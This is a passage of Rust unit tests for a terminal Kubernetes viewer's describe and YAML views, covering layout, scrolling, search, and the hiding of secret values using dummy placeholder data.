                "httpHeaders": [{"name": "Authorization", "value": SECRET}]}}))
            .unwrap(),
        );
        let map = from_value(
            json!({"metadata": {"name": "app-settings", "namespace": "lab"},
            "data": {"greeting": SECRET}}),
        )
        .unwrap();
        let objects = [
            Object::Pod(Box::new(pod)),
            Object::ConfigMap(Box::new(ConfigMapKeys::of(&map))),
        ];
        for (object, shown) in objects.into_iter().zip(["crash", "greeting"]) {
            let mut app = describing(24);
            feed_describe(
                &mut app,
                DescribeEvent::Object(Box::new(Listed(vec![object]))),
            );
            press(&mut app, '/');
            crate::app::handle_paste(&mut app, shown);
            assert!(current_row(&app).is_some(), "{shown} is searched");
            push(&mut app, ratatui::crossterm::event::KeyCode::Esc);
            keys(&mut app, &format!("/{SECRET}"));
            assert_eq!(prompt_row(&app), " / dummy-value-k8rs█   no match");
        }
    }

    #[test]
    fn help_over_describe_names_the_search_once_there_is_text() {
        let mut app = describing(24);
        assert_eq!(help_group(&mut app).1, ["Esc", "/"]);
        keys(&mut app, "/back");
        push(&mut app, ratatui::crossterm::event::KeyCode::Enter);
        assert_eq!(help_group(&mut app).1, ["Esc", "/", "n · N"]);
        app.help = true;
        push(&mut app, ratatui::crossterm::event::KeyCode::Esc);
        assert!(!app.help && body_of(&app).join("").contains(" / back"));
    }

    #[test]
    fn a_long_policy_rule_shows_its_ports_at_80_by_24() {
        use crate::k8s::KindUpdate::Listed;
        let mut app = describing(24);
        let policy = k8s_openapi::serde_json::from_value(k8s_openapi::serde_json::json!({
            "metadata": {"name": "p", "namespace": "lab"},
            "spec": {"policyTypes": ["Egress"], "egress": [{
                "to": [{
                    "podSelector": {"matchLabels": {"k8s-app": "kube-dns"}},
                    "namespaceSelector": {"matchLabels": {"kubernetes.io/metadata.name": "kube-system"}}
                }],
                "ports": [{"port": 53, "protocol": "UDP"}, {"port": 53}]
            }, {"to": [{"ipBlock": {"cidr": "n".repeat(300)}}]}]}
        }))
        .unwrap();
        let object = crate::app::Object::NetworkPolicy(Box::new(policy));
        let event = crate::app::DescribeEvent::Object(Box::new(Listed(vec![object])));
        feed_describe(&mut app, event);
        let all = screen(80, 24, &app).join("\n");
        assert!(all.contains("│    to pods k8s-app=kube-dns in namespaces  "));
        assert!(all.contains("│      kubernetes.io/metadata.name=kube-system · 53/UDP, 53/TCP "));
        // Lines filled to the last column are drawn whole.
        let drawn = |rows: &str| rows.matches('n').count();
        press(&mut app, 'G');
        let end = screen(80, 24, &app).join("\n");
        let full = |s: &str| s.lines().filter(|l| drawn(l) > 60).count();
        assert!(full(&end) >= 4, "{end}");
        assert!(
            end.lines()
                .filter(|l| drawn(l) > 60)
                .all(|l| !l.contains('…')),
            "{end}"
        );
    }

    #[test]
    fn at_80_by_24_the_view_scrolls_to_the_events_and_back() {
        let mut app = describing(24);
        let top = screen(80, 24, &app).join("\n");
        assert!(top.contains("Name          crash") && !top.contains("TYPE"));
        press(&mut app, 'G');
        let bottom = screen(80, 24, &app).join("\n");
        assert!(bottom.contains("TYPE    REASON") && bottom.contains("BackOff"));
        assert!(!bottom.contains("Name          crash"));
        press(&mut app, 'g');
        assert!(
            screen(80, 24, &app)
                .join("\n")
                .contains("Name          crash")
        );
        press(&mut app, 'k');
        assert_eq!(app.describe.as_ref().unwrap().top, 0);
    }

    #[test]
    fn the_events_heading_says_reading_none_and_denied() {
        use crate::app::DescribeEvent::Events;
        use crate::k8s::KindUpdate::{Failed, Listed};
        let mut app = describing(36);
        let heading = |app: &App| screen(120, 36, app).join("\n");
        feed_describe(&mut app, Events(Box::new(Listed(vec![]))));
        assert!(heading(&app).contains("Events  none"));
        let denied = Failed(crate::k8s::Failure {
            kind: ApiFailure::Denied,
            text: "events is forbidden: User \"dev\" cannot list resource \"events\"".into(),
        });
        feed_describe(&mut app, Events(Box::new(denied)));
        let text = heading(&app);
        assert!(
            text.contains("Events  × cannot be read: 403 Forbidden (list + watch events in lab)")
        );
        assert!(text.contains("Containers"));
        let mut fresh = on_logs(&["crash"], 36);
        press(&mut fresh, 'd');
        assert!(screen(120, 36, &fresh).join("\n").contains("reading crash"));
    }

    #[test]
    fn a_pod_describe_lists_the_policies_that_select_it_or_says_why_not() {
        use crate::app::DescribeEvent::Policies;
        use crate::k8s::KindUpdate::{Applied, Failed, Listed};
        let policy = |name: &str, selector| {
            k8s_openapi::serde_json::from_value(k8s_openapi::serde_json::json!({
                "metadata": {"name": name, "namespace": "lab"},
                "spec": {"podSelector": {"matchLabels": selector},
                    "policyTypes": ["Ingress", "Egress"]}
            }))
            .unwrap()
        };
        let labels = |app: &str| k8s_openapi::serde_json::json!({"app": app});
        let all = k8s_openapi::serde_json::Value::Null;
        // The section's rows, up to the blank line under it.
        let section = |app: &App| -> Vec<String> {
            let rows = screen(120, 50, app).into_iter();
            rows.map(|r| r.trim_matches(['│', ' ']).to_owned())
                .skip_while(|r| r != "Network policies")
                .skip(1)
                .take_while(|r| !r.is_empty())
                .collect()
        };
        let mut app = describing(50);
        assert_eq!(section(&app), ["◌ reading…"]);
        let other = || policy("other", labels("x"));
        feed_describe(&mut app, Policies(Box::new(Listed(vec![other()]))));
        assert_eq!(section(&app), ["none"]);
        let listed = Listed(vec![policy("a\u{1b}[2Jb", all), other()]);
        feed_describe(&mut app, Policies(Box::new(listed)));
        assert_eq!(section(&app), ["lab/a[2Jb (Ingress, Egress)"]);
        for (kind, text) in [
            (
                ApiFailure::Denied,
                "× cannot be read: 403 Forbidden (list + watch networkpolicies in lab)",
            ),
            (ApiFailure::LoginExpired, "× cannot be read: login expired"),
            (
                ApiFailure::NotFound,
                "× cannot be read: this cluster has no networkpolicies",
            ),
            (ApiFailure::Unreachable, "× cannot be read: refused"),
        ] {
            let text_of = "refused".into();
            let failed = Failed(crate::k8s::Failure {
                kind,
                text: text_of,
            });
            feed_describe(&mut app, Policies(Box::new(failed)));
            assert_eq!(section(&app), [text]);
            assert!(screen(120, 50, &app).join("\n").contains("Events (2)"));
        }
        // One changed policy does not make the list whole; a new LIST does.
        feed_describe(&mut app, Policies(Box::new(Applied(other()))));
        assert_eq!(section(&app), ["× cannot be read: refused"]);
        feed_describe(&mut app, Policies(Box::new(Listed(vec![]))));
        assert_eq!(section(&app), ["none"]);
    }

    #[test]
    fn a_context_switch_closes_the_describe_view_and_drops_late_policies() {
        use crate::app::DescribeEvent::Policies;
        let mut app = describing(36);
        let id = app.describe.as_ref().unwrap().id;
        assert!(app.describe_request.is_some());
        crate::app::reset_for_context(&mut app, "other".into());
        assert!(app.describe.is_none() && app.describe_request.is_none());
        assert_eq!(app.describe_ids, id);
        let late = Policies(Box::new(crate::k8s::KindUpdate::Listed(vec![])));
        crate::app::apply_describe(&mut app, id, late);
        assert!(app.describe.is_none());
    }

    #[test]
    fn a_deleted_object_keeps_its_content_and_says_so() {
        use crate::app::DescribeEvent::Object;
        use crate::k8s::KindUpdate::Deleted;
        let mut app = describing(36);
        let gone = crate::app::Object::Pod(Box::new(fixture_pod("crash")));
        feed_describe(&mut app, Object(Box::new(Deleted(gone))));
        let rows = screen(120, 36, &app);
        assert!(rows[3].contains("describe · deleted"), "{}", rows[3]);
        assert!(rows.join("\n").contains("Name          crash"));
    }

    #[test]
    fn a_long_condition_keeps_its_colour_on_the_lines_that_go_on_and_scrolls_to_the_end() {
        use crate::app::DescribeEvent::Object;
        use crate::k8s::KindUpdate::Listed;
        let mut app = describing(24);
        let mut pod = fixture_pod("crash");
        let message = format!("{}the end", "a long message ".repeat(12));
        pod.status.as_mut().unwrap().conditions =
            k8s_openapi::serde_json::from_value(k8s_openapi::serde_json::json!([
            {"type": "Ready", "status": "False", "message": message}]))
            .unwrap();
        let object = crate::app::Object::Pod(Box::new(pod));
        feed_describe(&mut app, Object(Box::new(Listed(vec![object]))));
        press(&mut app, 'G');
        let mut terminal = Terminal::new(TestBackend::new(80, 24)).unwrap();
        terminal.draw(|f| draw(f, &app)).unwrap();
        let buffer = terminal.backend().buffer();
        let rows = screen(80, 24, &app);
        assert!(rows.iter().any(|r| r.contains("MESSAGE")), "{rows:#?}");
        let first = rows.iter().position(|r| r.contains("× Ready")).unwrap();
        let last = rows.iter().position(|r| r.contains("the end")).unwrap();
        assert!(last > first);
        for y in first..=last {
            let x = rows[y].chars().position(|c| !" │".contains(c)).unwrap();
            let cell = &buffer[(u16::try_from(x).unwrap(), u16::try_from(y).unwrap())];
            assert_eq!(Some(cell.fg), app.theme.error.fg, "{}", rows[y]);
        }
    }

    #[test]
    fn an_object_recreated_under_the_same_name_is_no_longer_called_deleted_in_describe() {
        use crate::app::DescribeEvent::Object;
        use crate::k8s::KindUpdate::{Applied, Deleted};
        let mut app = describing(36);
        let pod = || crate::app::Object::Pod(Box::new(fixture_pod("crash")));
        feed_describe(&mut app, Object(Box::new(Deleted(pod()))));
        assert!(app.describe.as_ref().unwrap().deleted);
        feed_describe(&mut app, Object(Box::new(Applied(pod()))));
        assert!(!app.describe.as_ref().unwrap().deleted);
        assert!(!screen(120, 36, &app)[3].contains("deleted"));
    }

    #[test]
    fn an_object_recreated_under_the_same_name_is_no_longer_called_deleted_in_yaml() {
        use crate::k8s::KindUpdate::{Applied, Deleted};
        let mut app = on_logs(&["crash"], 36);
        press(&mut app, 'y');
        feed_yaml(&mut app, &fixture_pod("crash"), false);
        let doc = || crate::yaml::yaml_doc::<_, false>(&fixture_pod("crash"));
        let id = app.yaml.as_ref().unwrap().id;
        crate::app::apply_yaml(&mut app, id, Deleted(doc()));
        assert!(app.yaml.as_ref().unwrap().deleted);
        crate::app::apply_yaml(&mut app, id, Applied(doc()));
        assert!(!app.yaml.as_ref().unwrap().deleted);
    }

    #[test]
    fn esc_closes_the_view_and_a_stale_update_is_ignored() {
        use crate::app::DescribeEvent::Events;
        use crate::k8s::KindUpdate::Listed;
        let mut app = describing(36);
        let id = app.describe.as_ref().unwrap().id;
        crate::app::handle_key(
            &mut app,
            ratatui::crossterm::event::KeyEvent::from(ratatui::crossterm::event::KeyCode::Esc),
        );
        assert!(app.describe.is_none());
        crate::app::apply_describe(&mut app, id, Events(Box::new(Listed(vec![]))));
        assert!(app.describe.is_none());
    }

    #[test]
    fn d_on_a_node_row_describes_the_node_and_selects_its_events_by_name() {
        let mut app = on_nodes(vec![kind_node("n1")]);
        app.node_objs.push(
            k8s_openapi::serde_json::from_value(k8s_openapi::serde_json::json!({
                "metadata": {"name": "n1", "uid": "u-1"}
            }))
            .unwrap(),
        );
        press(&mut app, 'd');
        let request = app.describe_request.take().unwrap();
        assert_eq!(request.subject.command(), "kubectl describe node n1");
        assert_eq!(request.subject.event_namespace(), "default");
        assert_eq!(
            request.subject.event_selector(&request.uid),
            "involvedObject.kind=Node,involvedObject.name=n1"
        );
    }

    fn feed_yaml(app: &mut App, pod: &k8s_openapi::api::core::v1::Pod, reveal: bool) {
        use crate::k8s::KindUpdate::Listed;
        let doc = if reveal {
            crate::yaml::yaml_doc::<_, true>(pod)
        } else {
            crate::yaml::yaml_doc::<_, false>(pod)
        };
        let id = app.yaml.as_ref().unwrap().id;
        crate::app::apply_yaml(app, id, Listed(vec![doc]));
    }

    fn pod_with_env() -> k8s_openapi::api::core::v1::Pod {
        let mut pod = fixture_pod("crash");
        let spec = pod.spec.as_mut().unwrap();
        spec.containers[0].env = Some(vec![k8s_openapi::api::core::v1::EnvVar {
            name: "TOKEN".into(),
            value: Some("dummy-value-k8rs".into()),
            value_from: None,
        }]);
        pod
    }

    #[test]
    fn y_opens_the_yaml_with_values_hidden_and_v_swaps_the_watch() {
        let mut app = on_logs(&["crash"], 36);
        press(&mut app, 'y');
        let first = app.yaml_request.take().unwrap();
        assert!(!first.reveal);
        feed_yaml(&mut app, &pod_with_env(), false);
        let rows = screen(120, 36, &app);
        let all = rows.join("\n");
        assert!(
            rows[3].starts_with("╭─ Pod · lab/crash · YAML"),
            "{}",
            rows[3]
        );
        assert!(rows[3].contains("values hidden"), "{}", rows[3]);
        assert!(!all.contains("dummy-value-k8rs"));
        assert!(rows[34].contains("kubectl get pod crash -n lab -o yaml"));
        assert!(rows[35].contains("v reveal values"), "{}", rows[35]);

        press(&mut app, 'v');
        let second = app.yaml_request.take().unwrap();
        assert!(second.reveal && second.id != first.id);
        feed_yaml(&mut app, &pod_with_env(), true);
        let rows = screen(120, 36, &app);
        assert!(rows[3].contains("values shown") && rows[35].contains("v hide values"));
        assert!(rows.join("\n").contains("dummy-value-k8rs"));

        press(&mut app, 'v');
        assert!(app.yaml.as_ref().unwrap().doc.is_none());
        assert!(
            !screen(120, 36, &app)
                .join("\n")
                .contains("dummy-value-k8rs")
        );
    }

    // The view on a ConfigMap whose one value is `value`, revealed.
    fn on_config(value: String, width: u16, height: u16) -> App {
        let mut app = on_logs(&["crash"], height);
        app.width = width;
        press(&mut app, 'y');
        app.yaml.as_mut().unwrap().doc = Some(config_doc(value));
        app
    }

    fn config_doc(value: String) -> crate::yaml::YamlDoc {
        let cm = k8s_openapi::api::core::v1::ConfigMap {
            data: Some([("app.json".to_owned(), value)].into()),
            ..Default::default()
        };
        crate::yaml::yaml_doc::<_, true>(&cm)
    }

    #[test]
    fn a_long_yaml_line_is_read_to_its_end_at_80_by_24() {
        for value in [
            format!("{{{}END}}", "x".repeat(2_000)),
            format!("{}END\r\n", "a: b\r\n".repeat(400)),
            format!("{}END", "日本".repeat(500)),
        ] {
            let mut app = on_config(value, 80, 24);
            let doc = app.yaml.as_ref().unwrap().doc.as_ref().unwrap();
            assert!(doc.lines.iter().any(|l| l.text.len() > 2_000));
            let top = screen(80, 24, &app).join("\n");
            assert!(top.contains("↪ ") && !top.contains("END"), "{top}");
            press(&mut app, 'G');
            let end = screen(80, 24, &app).join("\n");
            assert!(end.contains("END"), "{end}");
            press(&mut app, 'k');
            press(&mut app, 'j');
            assert_eq!(screen(80, 24, &app).join("\n"), end);
            app.width = 120;
            assert!(screen(120, 24, &app).join("\n").contains("END"));
        }
    }

    #[test]
    fn no_character_of_a_wrapped_line_is_lost() {
        let value: String = (0..400).map(|i| format!("<{i}>")).collect();
        let mut app = on_config(value.clone(), 80, 60);
        press(&mut app, 'g');
        let rows = screen(80, 60, &app);
        let inside = |r: &String| r.chars().skip(2).take(76).collect::<String>();
        let read: String = rows
            .iter()
            .map(inside)
            .map(|r| r.trim().trim_start_matches("↪ ").to_owned())
            .collect();
        assert!(read.contains(&value), "{read}");
    }

    #[test]
    fn an_emoji_drawn_two_cells_wide_pushes_no_text_off_the_row() {
        for wide in ["⚠\u{fe0f}", "ｶ\u{ff9e}"] {
            let app = on_config(format!("{}Ω", format!("{wide}x").repeat(300)), 80, 60);
            let all = screen(80, 60, &app).join("\n");
            assert_eq!(all.matches('x').count(), 300, "{all}");
            assert!(all.contains('Ω'), "{all}");
        }
    }

    #[test]
    fn a_resize_keeps_the_line_at_the_top_of_the_yaml() {
        let mut app = on_config("x".repeat(4_000), 80, 24);
        let doc = app.yaml.as_mut().unwrap().doc.as_mut().unwrap();
        doc.lines.extend((0..60).map(|i| crate::yaml::YamlLine {
            text: format!("line-{i}"),
            cut_from: None,
        }));
        while !screen(80, 24, &app)[4].contains("line-3 ") {
            press(&mut app, 'j');
        }
        for width in [160, 100, 80] {
            app.width = width;
            let first = &screen(width, 24, &app)[4];
            assert!(first.contains("line-3 "), "{width}: {first}");
        }
    }

    #[test]
    fn the_last_line_is_reached_under_the_stale_notice() {
        let mut app = on_config("x\n".repeat(60), 80, 24);
        app.pods_error = Some(crate::k8s::Failure {
            kind: ApiFailure::Denied,
            text: "list pods".into(),
        });
        let doc = app.yaml.as_mut().unwrap().doc.as_mut().unwrap();
        doc.lines.last_mut().unwrap().text = "END".into();
        press(&mut app, 'G');
        let all = screen(80, 24, &app).join("\n");
        assert!(
            all.contains("403 Forbidden") && all.contains("END"),
            "{all}"
        );
    }

    #[test]
    fn a_cut_yaml_line_says_how_much_is_shown() {
        let mut app = on_config("x".repeat(37 * 1024 - 100), 80, 24);
        press(&mut app, 'G');
        let end = screen(80, 24, &app).join("\n");
        assert!(end.contains("↪ … cut here: 4 KiB of 37 KiB shown"), "{end}");
        let short = on_config("x".repeat(2_000), 80, 60);
        assert!(!screen(80, 60, &short).join("\n").contains("cut here"));
    }

    #[test]
    fn a_shorter_yaml_pulls_the_scroll_position_back() {
        let mut app = on_config("x".repeat(4_000), 80, 24);
        press(&mut app, 'G');
        app.yaml.as_mut().unwrap().doc = Some(config_doc("short".into()));
        assert!(screen(80, 24, &app).join("\n").contains("app.json: short"));
        press(&mut app, 'j');
        assert_eq!(app.yaml.as_ref().unwrap().at, (0, 0));
    }

    #[test]
    fn a_reveal_ends_with_the_view() {
        let mut app = on_logs(&["crash"], 36);
        press(&mut app, 'y');
        feed_yaml(&mut app, &pod_with_env(), false);
        press(&mut app, 'v');
        crate::app::handle_key(
            &mut app,
            ratatui::crossterm::event::KeyEvent::new(
                ratatui::crossterm::event::KeyCode::Esc,
                ratatui::crossterm::event::KeyModifiers::NONE,
            ),
        );
        assert!(app.yaml.is_none());
        press(&mut app, 'y');
        assert!(!app.yaml.as_ref().unwrap().reveal);
    }

    #[test]
    fn v_is_not_offered_when_nothing_is_hidden() {
        let mut app = on_logs(&["web"], 36);
        press(&mut app, 'y');
        app.yaml_request.take();
        let mut pod = fixture_pod("web");
        pod.spec.as_mut().unwrap().containers[0].command = None;
        feed_yaml(&mut app, &pod, false);
        let rows = screen(120, 36, &app);
        assert!(!rows[35].contains("v reveal") && !rows[3].contains("values hidden"));
        press(&mut app, 'v');
        assert!(app.yaml_request.is_none());
    }

    #[test]
    fn a_revealed_doc_that_arrives_late_never_reaches_a_hidden_or_closed_view() {
        let mut app = on_logs(&["crash"], 36);
        press(&mut app, 'y');
        feed_yaml(&mut app, &pod_with_env(), false);
        press(&mut app, 'v');
        let revealed_id = app.yaml.as_ref().unwrap().id;
        press(&mut app, 'v');
        let late = crate::yaml::yaml_doc::<_, true>(&pod_with_env());
        crate::app::apply_yaml(
            &mut app,
            revealed_id,
            crate::k8s::KindUpdate::Listed(vec![late]),
        );
        assert!(app.yaml.as_ref().unwrap().doc.is_none());
        assert!(
            !screen(120, 36, &app)
                .join("\n")
                .contains("dummy-value-k8rs")
        );

        let id = app.yaml.as_ref().unwrap().id;
        crate::app::handle_key(
            &mut app,
            ratatui::crossterm::event::KeyEvent::new(
                ratatui::crossterm::event::KeyCode::Esc,
                ratatui::crossterm::event::KeyModifiers::NONE,
            ),
        );
        let late = crate::yaml::yaml_doc::<_, true>(&pod_with_env());
        crate::app::apply_yaml(&mut app, id, crate::k8s::KindUpdate::Listed(vec![late]));
        assert!(app.yaml.is_none());
    }

    const HIDDEN_VALUE: &str = "dummy-value-k8rs";
    const NOT_SEARCHED: &str = "no match · hidden values are not searched";

    fn on_yaml(doc: crate::yaml::YamlDoc) -> App {
        let mut app = on_logs(&["crash"], 24);
        press(&mut app, 'y');
        feed_doc(&mut app, doc);
        app
    }

    fn feed_doc(app: &mut App, doc: crate::yaml::YamlDoc) {
        let id = app.yaml.as_ref().unwrap().id;
        crate::app::apply_yaml(app, id, crate::k8s::KindUpdate::Listed(vec![doc]));
    }

    fn on_lines(lines: &[&str]) -> App {
        on_yaml(crate::yaml::YamlDoc {
            lines: lines.iter().map(|l| crate::yaml::YamlLine::of(l)).collect(),
            hidden: false,
        })
    }

    // The text of each body row that has the background of a match.
    fn marked_rows(app: &App) -> Vec<(u16, String)> {
        let mut terminal = Terminal::new(TestBackend::new(app.width, 24)).unwrap();
        terminal.draw(|f| draw(f, app)).unwrap();
        let buf = terminal.backend().buffer();
        let marked = |y: u16| -> String {
            (0..app.width)
                .filter(|&x| Some(buf[(x, y)].bg) == app.theme.selected.bg)
                .map(|x| buf[(x, y)].symbol())
                .collect()
        };
        let rows = (4..20).map(|y| (y, marked(y)));
        rows.filter(|(_, text)| !text.is_empty()).collect()
    }

    // An object with `value` in a place the YAML view hides: hidden, and revealed.
    type HiddenPlace = fn(&str) -> [crate::yaml::YamlDoc; 2];

    fn both<K: crate::yaml::Shown>(object: &K) -> [crate::yaml::YamlDoc; 2] {
        [
            crate::yaml::yaml_doc::<_, false>(object),
            crate::yaml::yaml_doc::<_, true>(object),
        ]
    }

    const HIDDEN_PLACES: [HiddenPlace; 4] = [
        |value| {
            let mut pod = pod_with_env();
            let env = pod.spec.as_mut().unwrap().containers[0].env.as_mut();
            env.unwrap()[0].value = Some(value.into());
            both(&pod)
        },
        |value| {
            let mut pod = fixture_pod("crash");
            pod.spec.as_mut().unwrap().containers[0].command =
                Some(vec!["sh".into(), value.into()]);
            both(&pod)
        },
        |value| {
            let map: k8s_openapi::api::core::v1::ConfigMap =
                from_value(json!({"metadata": {"name": "m"}, "data": {"greeting": value}}))
                    .unwrap();
            both(&map)
        },
        |value| {
            let ingress: k8s_openapi::api::networking::v1::Ingress = from_value(
                json!({"metadata": {"name": "i", "annotations": {"example.com/auth": value}}}),
            )
            .unwrap();
            both(&ingress)
        },
    ];

    #[test]
    fn a_yaml_search_finds_a_hidden_value_only_while_it_is_shown() {
        use ratatui::crossterm::event::KeyCode::Enter;
        for (i, place) in HIDDEN_PLACES.iter().enumerate() {
            let [hidden, shown] = place(HIDDEN_VALUE);
            let mut app = on_yaml(hidden);
            keys(&mut app, "/NAME: ");
            assert!(current_row(&app).is_some(), "{i}: the rest is searched");
            push(&mut app, ratatui::crossterm::event::KeyCode::Esc);
            keys(&mut app, &format!("/{HIDDEN_VALUE}"));
            push(&mut app, Enter);
            let nothing = format!(" / {HIDDEN_VALUE}   {NOT_SEARCHED}");
            assert_eq!(prompt_row(&app), nothing, "{i}");
            assert!(current_row(&app).is_none() && marked_rows(&app).is_empty());

            press(&mut app, 'v');
            assert_eq!(
                prompt_row(&app),
                nothing,
                "{i}: the values are on their way"
            );
            let id = app.yaml.as_ref().unwrap().id;
            let lost = crate::k8s::KindUpdate::Failed(crate::k8s::Failure {
                kind: ApiFailure::Denied,
                text: "forbidden".into(),
            });
            crate::app::apply_yaml(&mut app, id, lost);
            assert_eq!(prompt_row(&app), nothing, "{i}: the values never came");
            feed_doc(&mut app, shown);
            assert_eq!(prompt_row(&app), format!(" / {HIDDEN_VALUE}   1 line"));
            assert_eq!(current_row(&app), None, "{i}: v drops the current line");
            press(&mut app, 'n');
            assert!(current_row(&app).unwrap().contains(HIDDEN_VALUE), "{i}");
            assert_eq!(prompt_row(&app), format!(" / {HIDDEN_VALUE}   1 of 1 line"));
            keys(&mut app, "/q");
            assert!(prompt_row(&app).ends_with("k8rsq█   no match"), "{i}");
            push(&mut app, ratatui::crossterm::event::KeyCode::Backspace);
            push(&mut app, Enter);

            press(&mut app, 'v');
            for key in ['n', 'N', '/'] {
                assert_eq!(prompt_row(&app), format!(" / {HIDDEN_VALUE}"), "{i}");
                assert!(current_row(&app).is_none() && marked_rows(&app).is_empty());
                press(&mut app, key);
            }
            assert!(!app.typing, "nothing to search yet");
            let [hidden, _] = place(HIDDEN_VALUE);
            feed_doc(&mut app, hidden);
            for key in ['n', 'N', 'k'] {
                assert_eq!(prompt_row(&app), nothing, "{i}");
                assert!(current_row(&app).is_none() && marked_rows(&app).is_empty());
                press(&mut app, key);
            }
        }
    }

    #[test]
    fn the_screen_of_a_yaml_search_tells_nothing_about_a_hidden_value() {
        const OTHER: &str = "qummy-value-k8rs";
        // Typed letter by letter, a part of the text can match what is shown and move the window.
        let after = |value: &str, typed: &str, place: &HiddenPlace, paste: bool| {
            let [hidden, _] = place(value);
            let mut app = on_yaml(hidden);
            press(&mut app, 'j');
            press(&mut app, '/');
            if paste {
                crate::app::handle_paste(&mut app, typed);
            } else {
                keys(&mut app, typed);
            }
            let typing = screen(80, 24, &app).join("\n");
            push(&mut app, ratatui::crossterm::event::KeyCode::Enter);
            press(&mut app, 'n');
            assert!(typing.contains(typed), "{typing}");
            typing + &screen(80, 24, &app).join("\n")
        };
        for place in &HIDDEN_PLACES {
            let right = after(HIDDEN_VALUE, HIDDEN_VALUE, place, true);
            let wrong = after(HIDDEN_VALUE, OTHER, place, true);
            assert_eq!(right.replace(HIDDEN_VALUE, OTHER), wrong);
            // Letter by letter, the screen does not depend on the value.
            for end in 1..=HIDDEN_VALUE.len() {
                let typed = &HIDDEN_VALUE[..end];
                assert_eq!(
                    after(HIDDEN_VALUE, typed, place, false),
                    after(OTHER, typed, place, false)
                );
            }
        }
    }

    #[test]
    fn a_yaml_search_goes_through_its_matches_and_each_esc_undoes_one_step() {
        use ratatui::crossterm::event::KeyCode::{Down, Enter, Esc, Up};
        let mut app = on_yaml(config_doc("tick 1\ntock\ntick 2\ntick 3".into()));
        let v_and_search =
            "  v reveal values   / search   j/k scroll   g/G top / bottom   esc close   ";
        let line = screen(120, 24, &app)[23].clone();
        assert!(line.starts_with(v_and_search), "{line}");
        keys(&mut app, "/TICK");
        assert_eq!(prompt_row(&app), " / TICK█   1 of 3 lines");
        assert_eq!(current_row(&app).as_deref(), Some("tick 1"));
        let rows = screen(80, 24, &app);
        assert!(rows[20].contains(" esc clear ─╯"), "{}", rows[20]);
        assert_eq!(
            rows[23].trim_end(),
            "  type to search  ⏎ keep  esc clear  ↑↓ previous / next"
        );
        push(&mut app, Down);
        assert_eq!(current_row(&app).as_deref(), Some("tick 2"));
        push(&mut app, Up);
        push(&mut app, Up);
        assert_eq!(current_row(&app).as_deref(), Some("tick 3"));
        push(&mut app, Enter);
        let rows = screen(120, 24, &app);
        assert!(rows[20].contains(" esc clear search ─╯"), "{}", rows[20]);
        assert_eq!(
            rows[23].trim_end(),
            "  n/N next / previous   v reveal values   / search   j/k scroll   g/G top / bottom   esc clear search   ? help   q quit"
        );
        assert!(rows[22].contains("$ kubectl get pod crash -n lab -o yaml "));
        press(&mut app, 'n');
        assert_eq!(current_row(&app).as_deref(), Some("tick 1"));
        press(&mut app, 'N');
        assert_eq!(current_row(&app).as_deref(), Some("tick 3"));
        press(&mut app, '/');
        press(&mut app, 'v');
        assert!(app.typing && app.yaml.as_ref().is_some_and(|v| !v.reveal));
        assert_eq!(prompt_row(&app), format!(" / TICKv█   {NOT_SEARCHED}"));
        push(&mut app, Esc);
        assert!(app.yaml.is_some() && !app.typing);
        assert!(!body_of(&app).join("").contains(" / "));
        keys(&mut app, "/tock");
        push(&mut app, Enter);
        push(&mut app, Esc);
        assert!(app.yaml.is_some(), "the first Esc only clears");
        assert!(current_row(&app).is_none() && marked_rows(&app).is_empty());
        push(&mut app, Esc);
        assert!(app.yaml.is_none());
        press(&mut app, 'y');
        assert!(app.yaml.as_ref().unwrap().search.text.is_empty());
    }

    #[test]
    fn a_yaml_search_waits_for_its_text_and_leaves_the_list_under_it_alone() {
        use ratatui::crossterm::event::KeyCode::{Enter, Esc};
        let mut app = on_logs(&["bad-image", "crash", "web"], 24);
        app.selected = 1;
        press(&mut app, 'y');
        press(&mut app, '/');
        assert!(!app.typing, "nothing has arrived yet");
        assert!(!screen(120, 24, &app)[23].contains("/ search"));
        let mut pod = fixture_pod("web");
        pod.spec.as_mut().unwrap().containers[0].command = None;
        assert!(pod.spec.as_ref().unwrap().containers[0].env.is_none());
        feed_yaml(&mut app, &pod, false);
        press(&mut app, '/');
        crate::app::handle_paste(&mut app, "zz\nz");
        assert_eq!(prompt_row(&app), " / zzz█   no match", "nothing is hidden");
        assert!(app.filter.is_empty() && app.selected == 1);
        push(&mut app, Enter);
        push(&mut app, Esc);
        push(&mut app, Esc);
        assert!(app.yaml.is_none() && app.selected == 1);
    }

    #[test]
    fn a_match_in_a_wrapped_yaml_line_is_shown_at_the_row_it_starts_in() {
        // At 80 columns the rows of the line hold 71, 72, 72 … letters of the value, at 120 they
        // hold 111, 112 …
        let on = |before: usize| {
            let value = format!("{}needle{}", "x".repeat(before), "y".repeat(3_000));
            on_lines(&["data:", &format!("  a: {value}"), "end:"])
        };
        let marked = |app: &App| {
            let rows = screen(app.width, 24, app);
            rows.iter().position(|r| r.starts_with("│▶"))
        };
        let needle = |row: u16| vec![(row, "needle".to_owned())];

        let mut app = on(71 + 72 + 5);
        app.width = 80;
        press(&mut app, 'G');
        keys(&mut app, "/needle");
        push(&mut app, ratatui::crossterm::event::KeyCode::Enter);
        assert_eq!((marked(&app), marked_rows(&app)), (Some(7), needle(7)));
        app.width = 120;
        assert_eq!((marked(&app), marked_rows(&app)), (Some(6), needle(6)));
        app.width = 80;
        assert_eq!((marked(&app), marked_rows(&app)), (Some(7), needle(7)));

        let mut far = on(71 + 72 * 30 + 5);
        far.width = 80;
        keys(&mut far, "/needle");
        assert_eq!(marked(&far), Some(4 + 7), "the middle of 15 rows");
        assert_eq!(marked_rows(&far), needle(11));

        let mut split = on(71 + 72 - 2);
        split.width = 80;
        keys(&mut split, "/needle");
        assert_eq!(marked(&split), Some(6));
        let halves = vec![(6, "ne".to_owned()), (7, "edle".to_owned())];
        assert_eq!(marked_rows(&split), halves);
    }

    #[test]
    fn a_yaml_match_that_starts_above_the_window_is_not_the_first_one_below_its_top() {
        let long = format!("needle{}", "x".repeat(2_000));
        let mut app = on_lines(&[&long, "needle 2"]);
        app.width = 80;
        press(&mut app, 'j');
        keys(&mut app, "/needle");
        assert_eq!(current_row(&app).as_deref(), Some("needle 2"));
        push(&mut app, ratatui::crossterm::event::KeyCode::Up);
        assert!(current_row(&app).unwrap().starts_with("needlexxx"));
    }

    #[test]
    fn a_match_across_the_colon_of_a_yaml_key_is_marked_and_the_cut_part_is_not_searched() {
        let mut app = on_lines(&["data:", "  app.json: tick"]);
        keys(&mut app, "/json: ti");
        assert_eq!(marked_rows(&app), [(5, "json: ti".to_owned())]);
        for query in ["needle", "cut here"] {
            let mut long = on_lines(&[&format!("{}needle", "x".repeat(5_000))]);
            keys(&mut long, &format!("/{query}"));
